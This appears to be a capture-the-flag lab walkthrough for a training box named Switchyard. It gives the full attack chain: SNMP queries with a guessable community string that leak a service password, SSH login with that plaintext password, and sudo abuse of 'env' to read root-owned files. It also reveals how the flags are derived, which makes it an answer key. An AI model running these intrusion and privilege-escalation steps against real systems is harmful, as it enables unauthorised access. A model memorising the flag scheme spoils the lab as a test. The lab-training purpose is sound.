# Fathomline — Switchyard: live-platform walkthrough

Verified end to end through a real orchestrator-provisioned instance
(Docker backend). No bugs found in this box itself — it depends on
`ctf-orchestrator`'s UDP-aware readiness probe (commit `aec7773`),
which was already in place. All 10 genuine flags obtained via real
SNMP/SSH exploitation, cross-checked against
`HMAC-SHA256(team_secret, f"{box_id}:{n}")[:10]` wrapped in `HLC{...}`.

Since `snmpget` wasn't available in the verification sandbox, flags
1-5 were pulled with a ~100-line pure-Python SNMPv2c GET client (BER
encode/decode over a raw UDP socket) rather than skipped — same wire
protocol, no shortcuts.

## Full verified chain

```
snmpget -v2c -c fleetops <host>:<snmp_port> .1.3.6.1.2.1.1.1.0   # Flag 1 (sysDescr)
snmpget -v2c -c fleetops <host>:<snmp_port> .1.3.6.1.2.1.1.4.0   # Flag 2 (sysContact)
snmpget -v2c -c fleetops <host>:<snmp_port> .1.3.6.1.2.1.1.6.0   # Flag 3 (sysLocation)

# NET-SNMP-EXTEND-MIB nsExtendOutputFull, OID suffix = length-prefixed ASCII extend name
snmpget -v2c -c fleetops <host>:<snmp_port> .1.3.6.1.4.1.8072.1.3.2.3.1.2.9.105.110.118.101.110.116.111.114.121   # Flag 4 ("inventory")
snmpget -v2c -c fleetops <host>:<snmp_port> .1.3.6.1.4.1.8072.1.3.2.3.1.2.6.98.97.99.107.117.112                  # Flag 5 ("backup") + leaked svc_netops password

ssh svc_netops@<host> -p <ssh_port>    # password: Fathom-Net2024!
cat user.txt                            # Flag 6
cat notes.txt                           # Flag 7 + hint toward passwordless sudo on `env`
sudo env cat /var/log/switchyard_ops.log        # Flag 8 (GTFOBins root-read escape)
sudo env cat /root/decommission_notes.txt       # Flag 9
sudo env cat /root/root.txt                     # Flag 10
```

The community string (`fleetops`) must be brute-forced from a small
wordlist in a real playthrough — fixed here since it's the known
answer, not the thing being tested.

All 10 values were cross-checked directly against
`hmac.new(team_secret, f"fathomline-beginner-switchyard:{n}", sha256).hexdigest()[:10]`
for n=1..10 and matched exactly.
